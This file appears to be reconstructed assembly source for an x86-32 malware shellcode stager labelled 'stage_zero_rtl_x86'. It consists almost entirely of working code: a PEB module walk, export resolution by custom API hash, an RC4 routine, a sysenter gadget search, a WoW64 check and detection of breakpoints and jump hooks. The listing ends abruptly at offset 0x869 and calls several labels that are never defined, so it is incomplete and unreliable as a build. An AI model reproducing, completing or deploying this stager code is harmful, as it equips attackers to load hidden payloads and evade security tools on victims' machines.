/*
 * stage_zero_rtl_x86 - reconstructed position-independent x86-32 stage module
 * original record: 29_stage_zero_rtl_x86.bin (10160 bytes)
 *
 * Build: clang --target=i386-unknown-linux-gnu -c this.S -o obj; llvm-objcopy -O binary --only-section=.text obj out.bin
 * Layout: all code is position-independent and follows the original linear layout;
 *         the final 16 bytes are a constant tail table (all 0xff / 0x00) preserved as .byte.
 * Entry:  offset 0x0
 * API resolution: no IAT/imports.  A PEB module walk (module-name hash at 0x530)
 *         finds loaded DLLs; the export resolver at 0x410 resolves exports by the custom
 *         32-bit hash in the helper at 0x8c0 (see inline API-hash comments).
 * Wait logic: RTL variant; no WaitForSingleObject call, returns to the caller after setup.
 * Encrypted data: none embedded as a ciphertext blob; string/fragment constants are built from
 *         immediates and annotated below.  Server-side RC4 wrapping is outside this module.
 */
.intel_syntax noprefix
.text
.globl _start

/* entry stub: stack alignment / argument shuffle, then jump to the module initializer */
.L0:
_start:
    push edx   /* entry point (PIC) */
.L1:
    push ecx
.L2:
    call .L1e30
.L7:
    mov eax, dword ptr [esp + 0x1c]
.Lb:
    call .L2b
.L10:
    ret
.L11:
    mov eax, dword ptr [esp + 0x18]
.L15:
    call .L25
.L1a:
    ret
.L1b:
    mov eax, dword ptr [esp + 0x18]
.L1f:
    call .L25
.L24:
    ret
.L25:
    mov edx, esp
.L27:
    jmp dword ptr [esp + 0x20]
.L2b:
    mov edx, esp
.L2d:
    jmp dword ptr [esp + 0x24]
.L31:
    .byte 0x66,0x90   /* nop */
.L33:
    nop
.L34:
    .byte 0x66,0x90   /* nop */
.L36:
    .byte 0x66,0x90   /* nop */
.L38:
    .byte 0x66,0x90   /* nop */
.L3a:
    .byte 0x66,0x90   /* nop */
.L3c:
    .byte 0x66,0x90   /* nop */
.L3e:
    .byte 0x66,0x90   /* nop */
.L40:
    push ebp
.L41:
    xor eax, eax
.L43:
    push edi
.L44:
    push esi
.L45:
    push ebx
.L46:
    sub esp, 0x110
.L4c:
    mov ebp, dword ptr [esp + 0x130]
.L53:
    lea esi, [esp + 0x10]
.L57:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L5e:
    .byte 0x66,0x90   /* nop */
.L60:
    mov byte ptr [esi + eax], al
.L63:
    add eax, 1
.L66:
    cmp eax, 0x100
.L6b:
    jne short .L60
.L6d:
    xor ebx, ebx
.L6f:
    xor ecx, ecx
.L71:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L78:
    mov eax, ecx
.L7a:
    movzx edi, byte ptr [esi + ecx]
.L7e:
    cdq
.L7f:
    idiv dword ptr [esp + 0x134]
.L86:
    mov eax, edi
.L88:
    add al, byte ptr [ebp + edx]
.L8c:
    add ebx, eax
.L8e:
    movzx ebx, bl
.L91:
    lea eax, [esi + ebx]
.L94:
    movzx edx, byte ptr [eax]
.L97:
    mov byte ptr [esi + ecx], dl
.L9a:
    mov edx, edi
.L9c:
    add ecx, 1
.L9f:
    mov byte ptr [eax], dl
.La1:
    cmp ecx, 0x100
.La7:
    jne short .L78
.La9:
    mov eax, dword ptr [esp + 0x12c]
.Lb0:
    mov dword ptr [esp], esi
.Lb3:
    mov dword ptr [esp + 0xc], eax
.Lb7:
    mov eax, dword ptr [esp + 0x124]
.Lbe:
    mov dword ptr [esp + 8], eax
.Lc2:
    mov eax, dword ptr [esp + 0x128]
.Lc9:
    mov dword ptr [esp + 4], eax
.Lcd:
    call .Le0
.Ld2:
    add esp, 0x110
.Ld8:
    pop ebx
.Ld9:
    pop esi
.Lda:
    pop edi
.Ldb:
    pop ebp
.Ldc:
    ret
.Ldd:
    nop
.Lde:
    nop
.Ldf:
    nop
.Le0:
    push ebp
.Le1:
    push edi
.Le2:
    push esi
.Le3:
    push ebx
.Le4:
    sub esp, 4
.Le7:
    mov eax, dword ptr [esp + 0x24]
.Leb:
    mov edi, dword ptr [esp + 0x18]
.Lef:
    test eax, eax
.Lf1:
    je short .L144
.Lf3:
    xor ecx, ecx
.Lf5:
    xor ebx, ebx
.Lf7:
    xor edx, edx
.Lf9:
    mov dword ptr [esp], ecx
.Lfc:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L100:
    add ebx, 1
.L103:
    movzx ecx, byte ptr [esp]
.L107:
    movzx ebx, bl
.L10a:
    lea esi, [edi + ebx]
.L10d:
    movzx eax, byte ptr [esi]
.L110:
    add ecx, eax
.L112:
    movzx ecx, cl
.L115:
    lea ebp, [edi + ecx]
.L118:
    mov dword ptr [esp], ecx
.L11b:
    movzx ecx, byte ptr [ebp]
.L11f:
    mov byte ptr [esi], cl
.L121:
    mov ecx, dword ptr [esp + 0x1c]
.L125:
    mov byte ptr [ebp], al
.L128:
    add al, byte ptr [esi]
.L12a:
    mov esi, dword ptr [esp + 0x20]
.L12e:
    movzx eax, al
.L131:
    movzx eax, byte ptr [edi + eax]
.L135:
    xor al, byte ptr [esi + edx]
.L138:
    mov byte ptr [ecx + edx], al
.L13b:
    add edx, 1
.L13e:
    cmp edx, dword ptr [esp + 0x24]
.L142:
    jne short .L100
.L144:
    add esp, 4
.L147:
    pop ebx
.L148:
    pop esi
.L149:
    pop edi
.L14a:
    pop ebp
.L14b:
    ret
.L14c:
    nop
.L14d:
    nop
.L14e:
    nop
.L14f:
    nop
.L150:
    push ebp
.L151:
    xor ecx, ecx
.L153:
    push edi
.L154:
    push esi
.L155:
    push ebx
.L156:
    mov esi, dword ptr [esp + 0x14]
.L15a:
    xor ebx, ebx
.L15c:
    mov ebp, dword ptr [esp + 0x18]
.L160:
    mov eax, ecx
.L162:
    movzx edi, byte ptr [esi + ecx]
.L166:
    cdq
.L167:
    idiv dword ptr [esp + 0x1c]
.L16b:
    mov eax, edi
.L16d:
    add al, byte ptr [ebp + edx]
.L171:
    add ebx, eax
.L173:
    movzx ebx, bl
.L176:
    lea eax, [esi + ebx]
.L179:
    movzx edx, byte ptr [eax]
.L17c:
    mov byte ptr [esi + ecx], dl
.L17f:
    mov edx, edi
.L181:
    add ecx, 1
.L184:
    mov byte ptr [eax], dl
.L186:
    cmp ecx, 0x100
.L18c:
    jne short .L160
.L18e:
    pop ebx
.L18f:
    pop esi
.L190:
    pop edi
.L191:
    pop ebp
.L192:
    ret
.L193:
    nop
.L194:
    nop
.L195:
    nop
.L196:
    nop
.L197:
    nop
.L198:
    nop
.L199:
    nop
.L19a:
    nop
.L19b:
    nop
.L19c:
    nop
.L19d:
    nop
.L19e:
    nop
.L19f:
    nop
.L1a0:
    push ebp
.L1a1:
    push edi
.L1a2:
    push esi
.L1a3:
    push ebx
.L1a4:
    sub esp, 0x2c
.L1a7:
    movzx eax, byte ptr [esp + 0x50]
.L1ac:
    mov ebx, dword ptr [esp + 0x44]
.L1b0:
    mov edi, dword ptr [esp + 0x48]
.L1b4:
    mov esi, dword ptr [esp + 0x4c]
.L1b8:
    mov byte ptr [esp + 0x1b], al
.L1bc:
    cmp dword ptr [ebx], esi
.L1be:
    ja .L290
.L1c4:
    lea edx, [esi + 1]
.L1c7:
    mov eax, dword ptr fs:[0x18]
.L1cd:
    mov dword ptr [esp + 8], edx
.L1d1:
    mov edx, dword ptr [esp + 0x40]
.L1d5:
    mov dword ptr [esp + 4], 8
.L1dd:
    mov eax, dword ptr [eax + 0x30]
.L1e0:
    mov eax, dword ptr [eax + 0x18]
.L1e3:
    mov dword ptr [esp], eax
.L1e6:
    call dword ptr [edx + 0x90]
.L1ec:
    mov ecx, eax
.L1ee:
    mov eax, dword ptr [ebx]
.L1f0:
    sub esp, 0xc
.L1f3:
    cmp esi, eax
.L1f5:
    jbe short .L22a
.L1f7:
    mov dword ptr [esp + 0x1c], ecx
.L1fb:
    mov ebp, ecx
.L1fd:
    movzx ecx, byte ptr [esp + 0x1b]
.L202:
    jmp short .L219
.L204:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L208:
    mov byte ptr [ebp], dl
.L20b:
    mov eax, dword ptr [ebx]
.L20d:
    add ebp, 1
.L210:
    add eax, 1
.L213:
    mov dword ptr [ebx], eax
.L215:
    cmp eax, esi
.L217:
    jae short .L280
.L219:
    movzx edx, byte ptr [edi + eax]
.L21d:
    cmp dl, cl
.L21f:
    jne short .L208
.L221:
    add eax, 1
.L224:
    mov ecx, dword ptr [esp + 0x1c]
.L228:
    mov dword ptr [ebx], eax
.L22a:
    test ecx, ecx
.L22c:
    je short .L248
.L22e:
    mov eax, ecx
.L230:
    call .L2510
.L235:
    test eax, eax
.L237:
    je short .L248
.L239:
    add esp, 0x2c
.L23c:
    mov eax, ecx
.L23e:
    pop ebx
.L23f:
    pop esi
.L240:
    pop edi
.L241:
    pop ebp
.L242:
    ret
.L243:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L247:
    nop
.L248:
    mov eax, dword ptr fs:[0x18]
.L24e:
    mov dword ptr [esp + 8], ecx
.L252:
    mov dword ptr [esp + 4], 0
.L25a:
    mov eax, dword ptr [eax + 0x30]
.L25d:
    mov eax, dword ptr [eax + 0x18]
.L260:
    mov dword ptr [esp], eax
.L263:
    mov eax, dword ptr [esp + 0x40]
.L267:
    call dword ptr [eax + 0x98]
.L26d:
    xor ecx, ecx
.L26f:
    sub esp, 0xc
.L272:
    mov eax, ecx
.L274:
    add esp, 0x2c
.L277:
    pop ebx
.L278:
    pop esi
.L279:
    pop edi
.L27a:
    pop ebp
.L27b:
    ret
.L27c:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L280:
    mov ecx, dword ptr [esp + 0x1c]
.L284:
    jmp short .L22a
.L286:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L28d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L290:
    add esp, 0x2c
.L293:
    xor ecx, ecx
.L295:
    pop ebx
.L296:
    mov eax, ecx
.L298:
    pop esi
.L299:
    pop edi
.L29a:
    pop ebp
.L29b:
    ret
.L29c:
    nop
.L29d:
    nop
.L29e:
    nop
.L29f:
    nop
.L2a0:
    mov eax, dword ptr [esp + 4]
.L2a4:
    lea edx, [eax - 0x20]
.L2a7:
    cmp al, 0x60
.L2a9:
    cmova eax, edx
.L2ac:
    ret
.L2ad:
    nop
.L2ae:
    nop
.L2af:
    nop
.L2b0:
    push ebp
.L2b1:
    xor ebp, ebp
.L2b3:
    push edi
.L2b4:
    push esi
.L2b5:
    push ebx
.L2b6:
    sub esp, 0x1c
.L2b9:
    mov ebx, dword ptr [esp + 0x38]
.L2bd:
    mov dword ptr [esp], ebx
.L2c0:
    call .L24f0
.L2c5:
    mov edx, dword ptr [esp + 0x30]
.L2c9:
    mov esi, eax
.L2cb:
    test edx, edx
.L2cd:
    je short .L2dd
.L2cf:
    mov eax, dword ptr [esp + 0x30]
.L2d3:
    mov dword ptr [esp], eax
.L2d6:
    call .L24f0
.L2db:
    mov ebp, eax
.L2dd:
    mov eax, dword ptr [esp + 0x34]
.L2e1:
    test eax, eax
.L2e3:
    je .L370
.L2e9:
    mov eax, dword ptr [esp + 0x34]
.L2ed:
    mov dword ptr [esp], eax
.L2f0:
    call .L24f0
.L2f5:
    mov edi, eax
.L2f7:
    lea eax, [ebp + eax]
.L2fb:
    cmp esi, eax
.L2fd:
    jl .L390
.L303:
    test ebp, ebp
.L305:
    setg dl
.L308:
    test edi, edi
.L30a:
    setg al
.L30d:
    test dl, dl
.L30f:
    je .L3b0
.L315:
    test al, al
.L317:
    je .L3b0
.L31d:
    cmp ebp, esi
.L31f:
    jg short .L390
.L321:
    mov eax, dword ptr [esp + 0x30]
.L325:
    mov dword ptr [esp], ebx
.L328:
    mov dword ptr [esp + 4], eax
.L32c:
    call .L2540
.L331:
    test eax, eax
.L333:
    je short .L390
.L335:
    mov eax, dword ptr [esp + 0x34]
.L339:
    mov dword ptr [esp], ebx
.L33c:
    mov dword ptr [esp + 4], eax
.L340:
    call .L2540
.L345:
    test eax, eax
.L347:
    je short .L390
.L349:
    mov eax, dword ptr [esp + 0x30]
.L34d:
    mov dword ptr [esp], eax
.L350:
    call .L24f0
.L355:
    add ebx, eax
.L357:
    je short .L390
.L359:
    mov dword ptr [esp], ebx
.L35c:
    call .L24f0
.L361:
    cmp edi, eax
.L363:
    jg short .L390
.L365:
    sub eax, edi
.L367:
    je short .L390
.L369:
    mov byte ptr [ebx + eax], 0
.L36d:
    jmp short .L392
.L36f:
    nop
.L370:
    cmp ebp, esi
.L372:
    jg short .L390
.L374:
    test ebp, ebp
.L376:
    jle short .L390
.L378:
    mov eax, dword ptr [esp + 0x30]
.L37c:
    mov dword ptr [esp], ebx
.L37f:
    mov dword ptr [esp + 4], eax
.L383:
    call .L2540
.L388:
    test eax, eax
.L38a:
    jne short .L3a0
.L38c:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L390:
    xor ebx, ebx
.L392:
    add esp, 0x1c
.L395:
    mov eax, ebx
.L397:
    pop ebx
.L398:
    pop esi
.L399:
    pop edi
.L39a:
    pop ebp
.L39b:
    ret
.L39c:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L3a0:
    mov eax, dword ptr [esp + 0x30]
.L3a4:
    mov dword ptr [esp], eax
.L3a7:
    call .L24f0
.L3ac:
    add ebx, eax
.L3ae:
    jmp short .L392
.L3b0:
    cmp ebp, esi
.L3b2:
    jg short .L3b8
.L3b4:
    test dl, dl
.L3b6:
    jne short .L378
.L3b8:
    cmp esi, edi
.L3ba:
    jl short .L390
.L3bc:
    test al, al
.L3be:
    je short .L390
.L3c0:
    mov eax, dword ptr [esp + 0x34]
.L3c4:
    mov dword ptr [esp], ebx
.L3c7:
    mov dword ptr [esp + 4], eax
.L3cb:
    call .L2540
.L3d0:
    test eax, eax
.L3d2:
    je short .L390
.L3d4:
    sub esi, edi
.L3d6:
    je short .L390
.L3d8:
    mov byte ptr [ebx + esi], 0
.L3dc:
    jmp short .L392
.L3de:
    nop
.L3df:
    nop
.L3e0:
    mov edx, dword ptr [esp + 4]
.L3e4:
    mov eax, edx
.L3e6:
    xor eax, 9
.L3e9:
    add edx, eax
.L3eb:
    mov eax, edx
.L3ed:
    shl eax, 0xd
.L3f0:
    xor eax, edx
.L3f2:
    mov edx, eax
.L3f4:
    shr edx, 0x13
.L3f7:
    add eax, edx
.L3f9:
    ret
.L3fa:
    nop
.L3fb:
    nop
.L3fc:
    nop
.L3fd:
    nop
.L3fe:
    nop
.L3ff:
    nop
.L400:
    .byte 0xe9,0xdb,0xff,0xff,0xff   /* jmp 0x3e0 */
.L405:
    nop
.L406:
    nop
.L407:
    nop
.L408:
    nop
.L409:
    nop
.L40a:
    nop
.L40b:
    nop
.L40c:
    nop
.L40d:
    nop
.L40e:
    nop
.L40f:
    nop
/* API export resolver (PEB export directory walk, custom name hash) */
.L410:
    push ebp
.L411:
    push edi
.L412:
    push esi
.L413:
    push ebx
.L414:
    sub esp, 0x3c
.L417:
    mov ecx, dword ptr [esp + 0x58]
.L41b:
    mov eax, dword ptr [ecx + 0x3c]
.L41e:
    add eax, ecx
.L420:
    mov edi, dword ptr [eax + 0x78]
.L423:
    mov dword ptr [esp + 0x1c], eax
.L427:
    add edi, ecx
.L429:
    mov eax, dword ptr [edi + 0x24]
.L42c:
    mov ebx, dword ptr [edi + 0x20]
.L42f:
    mov dword ptr [esp + 0x14], eax
.L433:
    mov eax, dword ptr [edi + 0x1c]
.L436:
    add ebx, ecx
.L438:
    mov dword ptr [esp + 0x18], eax
.L43c:
    mov eax, dword ptr [edi + 0x18]
.L43f:
    test eax, eax
.L441:
    je short .L4b0
.L443:
    xor esi, esi
.L445:
    mov ebp, esi
.L447:
    mov esi, edi
.L449:
    jmp short .L45b
.L44b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L44f:
    nop
.L450:
    add ebp, 1
.L453:
    add ebx, 4
.L456:
    cmp dword ptr [esi + 0x18], ebp
.L459:
    jbe short .L4b0
.L45b:
    mov edi, dword ptr [esp + 0x58]
.L45f:
    add edi, dword ptr [ebx]
.L461:
    mov dword ptr [esp], edi
.L464:
    call .L8c0
.L469:
    cmp eax, dword ptr [esp + 0x54]
.L46d:
    jne short .L450
.L46f:
    mov eax, dword ptr [esp + 0x14]
.L473:
    mov edx, dword ptr [esp + 0x58]
.L477:
    mov esi, ebp
.L479:
    mov ecx, dword ptr [esp + 0x1c]
.L47d:
    lea eax, [eax + esi*2]
.L480:
    movzx eax, word ptr [eax + edx]
.L484:
    mov edx, dword ptr [esp + 0x18]
.L488:
    lea eax, [edx + eax*4]
.L48b:
    mov edx, dword ptr [esp + 0x58]
.L48f:
    mov eax, dword ptr [eax + edx]
.L492:
    mov edx, dword ptr [ecx + 0x78]
.L495:
    cmp eax, edx
.L497:
    jbe short .L4a0
.L499:
    add edx, dword ptr [ecx + 0x7c]
.L49c:
    cmp eax, edx
.L49e:
    jb short .L4c0
.L4a0:
    add eax, dword ptr [esp + 0x58]
.L4a4:
    add esp, 0x3c
.L4a7:
    pop ebx
.L4a8:
    pop esi
.L4a9:
    pop edi
.L4aa:
    pop ebp
.L4ab:
    ret
.L4ac:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L4b0:
    add esp, 0x3c
.L4b3:
    xor eax, eax
.L4b5:
    pop ebx
.L4b6:
    pop esi
.L4b7:
    pop edi
.L4b8:
    pop ebp
.L4b9:
    ret
.L4ba:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L4c0:
    mov dword ptr [esp], edi
.L4c3:
    mov dword ptr [esp + 0x2c], edi
.L4c7:
    mov dword ptr [esp + 0x24], 0
.L4cf:
    mov dword ptr [esp + 0x28], 0
.L4d7:
    call .L24f0
.L4dc:
    mov dword ptr [esp], edi
.L4df:
    mov word ptr [esp + 0x28], ax
.L4e4:
    call .L24f0
.L4e9:
    mov dword ptr [esp + 8], 0
.L4f1:
    add eax, 1
.L4f4:
    mov word ptr [esp + 0x2a], ax
.L4f9:
    lea eax, [esp + 0x24]
.L4fd:
    mov dword ptr [esp + 0xc], eax
.L501:
    lea eax, [esp + 0x28]
.L505:
    mov dword ptr [esp + 4], eax
.L509:
    mov eax, dword ptr [esp + 0x58]
.L50d:
    mov dword ptr [esp], eax
.L510:
    mov eax, dword ptr [esp + 0x50]
.L514:
    call dword ptr [eax + 0xa4]
.L51a:
    sub esp, 0x10
.L51d:
    mov eax, dword ptr [esp + 0x24]
.L521:
    add esp, 0x3c
.L524:
    pop ebx
.L525:
    pop esi
.L526:
    pop edi
.L527:
    pop ebp
.L528:
    ret
.L529:
    nop
.L52a:
    nop
.L52b:
    nop
.L52c:
    nop
.L52d:
    nop
.L52e:
    nop
.L52f:
    nop
/* PEB module lookup by uppercase UTF-16LE module-name hash */
.L530:
    push ebp
.L531:
    push edi
.L532:
    push esi
.L533:
    push ebx
.L534:
    sub esp, 0x8c
.L53a:
    mov eax, dword ptr fs:[0x30]
.L540:
    mov eax, dword ptr [eax + 0xc]
.L543:
    mov ebx, dword ptr [esp + 0xa4]
.L54a:
    mov esi, dword ptr [eax + 0xc]
.L54d:
    test esi, esi
.L54f:
    jne short .L576
.L551:
    jmp .L5f0
.L556:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L55d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L560:
    mov dword ptr [esp], edx
.L563:
    call .L920
.L568:
    cmp eax, ebx
.L56a:
    je .L5fd
.L570:
    mov esi, dword ptr [esi]
.L572:
    test esi, esi
.L574:
    je short .L5f0
.L576:
    mov edx, dword ptr [esi + 0x18]
.L579:
    test edx, edx
.L57b:
    je short .L5f0
.L57d:
    mov edx, dword ptr [esi + 0x30]
.L580:
    test edx, edx
.L582:
    je short .L5f0
.L584:
    test ebx, ebx
.L586:
    jne short .L560
.L588:
    movzx ebp, word ptr [esi + 0x2c]
.L58c:
    lea edi, [esp + 0x20]
.L590:
    mov ecx, 0x18
.L595:
    mov eax, ebx
.L597:
    rep stosd
.L599:
    mov dword ptr [esp + 0x1c], 0
.L5a1:
    test ebp, ebp
.L5a3:
    je short .L5c5
.L5a5:
    xor edi, edi
.L5a7:
    xor eax, eax
.L5a9:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L5b0:
    movzx ecx, byte ptr [edx + ecx]
.L5b4:
    add edi, 1
.L5b7:
    mov byte ptr [esp + eax + 0x1c], cl
.L5bb:
    movzx eax, di
.L5be:
    lea ecx, [eax + eax]
.L5c1:
    cmp ecx, ebp
.L5c3:
    jl short .L5b0
.L5c5:
    lea eax, [esp + 0x1c]
.L5c9:
    mov dword ptr [esp + 4], eax
.L5cd:
    mov eax, dword ptr [esp + 0xa0]
.L5d4:
    mov dword ptr [esp], eax
.L5d7:
    call .L6a0
.L5dc:
    test eax, eax
.L5de:
    je short .L570
.L5e0:
    mov eax, dword ptr [esi + 0x18]
.L5e3:
    add esp, 0x8c
.L5e9:
    pop ebx
.L5ea:
    pop esi
.L5eb:
    pop edi
.L5ec:
    pop ebp
.L5ed:
    ret
.L5ee:
    .byte 0x66,0x90   /* nop */
.L5f0:
    xor eax, eax
.L5f2:
    add esp, 0x8c
.L5f8:
    pop ebx
.L5f9:
    pop esi
.L5fa:
    pop edi
.L5fb:
    pop ebp
.L5fc:
    ret
.L5fd:
    mov eax, dword ptr [esp + 0xa8]
.L604:
    test eax, eax
.L606:
    je short .L5e0
.L608:
    mov eax, dword ptr [esi + 0x28]
.L60b:
    jmp short .L5f2
.L60d:
    nop
.L60e:
    nop
.L60f:
    nop
.L610:
    mov eax, dword ptr fs:[0x30]
.L616:
    mov eax, dword ptr [eax + 0xc]
.L619:
    jmp short .L623
.L61b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L61f:
    nop
.L620:
    sub eax, 1
.L623:
    cmp word ptr [eax], 0x5a4d   /* literal "MZ" */
.L628:
    jne short .L620
.L62a:
    mov edx, dword ptr [eax + 0x3c]
.L62d:
    lea ecx, [edx - 0x40]
.L630:
    cmp ecx, 0x3bf
.L636:
    ja short .L620
.L638:
    cmp dword ptr [eax + edx], 0x4550
.L63f:
    jne short .L620
.L641:
    ret
.L642:
    nop
.L643:
    nop
.L644:
    nop
.L645:
    nop
.L646:
    nop
.L647:
    nop
.L648:
    nop
.L649:
    nop
.L64a:
    nop
.L64b:
    nop
.L64c:
    nop
.L64d:
    nop
.L64e:
    nop
.L64f:
    nop
.L650:
    mov eax, dword ptr [esp + 4]
.L654:
    lea edx, [eax + 0x14]
.L657:
    jmp short .L667
.L659:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L660:
    add eax, 1
.L663:
    cmp edx, eax
.L665:
    je short .L680
.L667:
    cmp byte ptr [eax], 0xf
.L66a:
    jne short .L660
.L66c:
    cmp byte ptr [eax + 1], 0x34
.L670:
    jne short .L660
.L672:
    cmp byte ptr [eax + 2], 0xc3
.L676:
    jne short .L660
.L678:
    ret
.L679:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L680:
    xor eax, eax
.L682:
    ret
.L683:
    nop
.L684:
    nop
.L685:
    nop
.L686:
    nop
.L687:
    nop
.L688:
    nop
.L689:
    nop
.L68a:
    nop
.L68b:
    nop
.L68c:
    nop
.L68d:
    nop
.L68e:
    nop
.L68f:
    nop
.L690:
    mov eax, dword ptr fs:[0xc0]
.L696:
    test eax, eax
.L698:
    setne al
.L69b:
    movzx eax, al
.L69e:
    ret
.L69f:
    nop
.L6a0:
    push ebp
.L6a1:
    push edi
.L6a2:
    push esi
.L6a3:
    push ebx
.L6a4:
    sub esp, 0xd0
.L6aa:
    mov edi, dword ptr [esp + 0xe4]
.L6b1:
    test edi, edi
.L6b3:
    je .L7d0
.L6b9:
    mov eax, dword ptr [esp + 0xe8]
.L6c0:
    test eax, eax
.L6c2:
    je .L7d0
.L6c8:
    mov eax, edi
.L6ca:
    call .L2510
.L6cf:
    mov esi, eax
.L6d1:
    mov eax, dword ptr [esp + 0xe8]
.L6d8:
    call .L2510
.L6dd:
    xor ecx, ecx
.L6df:
    mov ebp, eax
.L6e1:
    test esi, esi
.L6e3:
    jle short .L703
.L6e5:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L6e8:
    movzx eax, byte ptr [edi + ecx]
.L6ec:
    lea ebx, [eax - 0x41]
.L6ef:
    lea edx, [eax + 0x20]
.L6f2:
    cmp bl, 0x1a
.L6f5:
    cmovb eax, edx
.L6f8:
    mov byte ptr [esp + ecx + 8], al
.L6fc:
    add ecx, 1
.L6ff:
    cmp esi, ecx
.L701:
    jne short .L6e8
.L703:
    mov edi, dword ptr [esp + 0xe8]
.L70a:
    xor edx, edx
.L70c:
    test ebp, ebp
.L70e:
    jle short .L72b
.L710:
    movzx eax, byte ptr [edi + edx]
.L714:
    lea ebx, [eax - 0x41]
.L717:
    lea ecx, [eax + 0x20]
.L71a:
    cmp bl, 0x1a
.L71d:
    cmovb eax, ecx
.L720:
    mov byte ptr [esp + edx + 0x6c], al
.L724:
    add edx, 1
.L727:
    cmp ebp, edx
.L729:
    jne short .L710
.L72b:
    mov byte ptr [esp + esi + 8], 0
.L730:
    xor eax, eax
.L732:
    mov byte ptr [esp + ebp + 0x6c], 0
.L737:
    jmp short .L74b
.L739:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L740:
    add eax, 1
.L743:
    cmp dl, cl
.L745:
    jne .L7e0
.L74b:
    movzx edx, byte ptr [esp + eax + 8]
.L750:
    movzx ecx, byte ptr [esp + eax + 0x6c]
.L755:
    test dl, dl
.L757:
    jne short .L740
.L759:
    movzx edx, cl
.L75c:
    neg edx
.L75e:
    mov eax, 1
.L763:
    test edx, edx
.L765:
    je short .L7be
.L767:
    movzx esi, byte ptr [esp + 0x6c]
.L76c:
    mov ebx, esi
.L76e:
    test bl, bl
.L770:
    je short .L7be
.L772:
    movzx ebx, byte ptr [esp + 8]
.L777:
    test bl, bl
.L779:
    je short .L7be
.L77b:
    mov edx, esi
.L77d:
    mov eax, ebx
.L77f:
    lea ecx, [esp + 8]
.L783:
    mov esi, ebx
.L785:
    mov ebx, edx
.L787:
    jmp short .L79b
.L789:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L790:
    movzx eax, byte ptr [ecx + 1]
.L794:
    add ecx, 1
.L797:
    test al, al
.L799:
    je short .L7f0
.L79b:
    cmp bl, al
.L79d:
    jne short .L790
.L79f:
    mov edx, ebx
.L7a1:
    xor eax, eax
.L7a3:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L7a7:
    nop
.L7a8:
    cmp dl, byte ptr [ecx + eax]
.L7ab:
    jne short .L790
.L7ad:
    add eax, 1
.L7b0:
    movzx edx, byte ptr [esp + eax + 0x6c]
.L7b5:
    test dl, dl
.L7b7:
    jne short .L7a8
.L7b9:
    mov eax, 1
.L7be:
    add esp, 0xd0
.L7c4:
    pop ebx
.L7c5:
    pop esi
.L7c6:
    pop edi
.L7c7:
    pop ebp
.L7c8:
    ret
.L7c9:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L7d0:
    add esp, 0xd0
.L7d6:
    xor eax, eax
.L7d8:
    pop ebx
.L7d9:
    pop esi
.L7da:
    pop edi
.L7db:
    pop ebp
.L7dc:
    ret
.L7dd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L7e0:
    sub edx, ecx
.L7e2:
    .byte 0xe9,0x77,0xff,0xff,0xff   /* jmp 0x75e */
.L7e7:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L7ee:
    .byte 0x66,0x90   /* nop */
.L7f0:
    mov eax, ebx
.L7f2:
    mov ebx, esi
.L7f4:
    mov esi, eax
.L7f6:
    lea eax, [esp + 0x6c]
.L7fa:
    mov edx, esi
.L7fc:
    jmp short .L80b
.L7fe:
    .byte 0x66,0x90   /* nop */
.L800:
    movzx edx, byte ptr [eax + 1]
.L804:
    add eax, 1
.L807:
    test dl, dl
.L809:
    je short .L7d0
.L80b:
    cmp bl, dl
.L80d:
    jne short .L800
.L80f:
    mov ecx, ebx
.L811:
    xor edx, edx
.L813:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L817:
    nop
.L818:
    cmp byte ptr [eax + edx], cl
.L81b:
    jne short .L800
.L81d:
    add edx, 1
.L820:
    movzx ecx, byte ptr [esp + edx + 8]
.L825:
    test cl, cl
.L827:
    jne short .L818
.L829:
    jmp short .L7b9
.L82b:
    nop
.L82c:
    nop
.L82d:
    nop
.L82e:
    nop
.L82f:
    nop
.L830:
    push ebx
.L831:
    mov eax, dword ptr [esp + 8]
.L835:
    mov ecx, dword ptr [esp + 0xc]
.L839:
    cmp byte ptr [eax - 1], 0xcc
.L83d:
    je short .L87d
.L83f:
    mov edx, dword ptr [esp + 0x10]
.L843:
    test edx, edx
.L845:
    je short .L860
.L847:
    cmp byte ptr [eax + 3], 0xe9
.L84b:
    movzx ebx, byte ptr [eax]
.L84e:
    je short .L855
.L850:
    cmp bl, 0xe9
.L853:
    jne short .L888
.L855:
    add ecx, 1
.L858:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L85f:
    nop
.L860:
    mov edx, eax
.L862:
    sub eax, 0x20
.L865:
    cmp byte ptr [eax + 3], 0xe9
.L869:
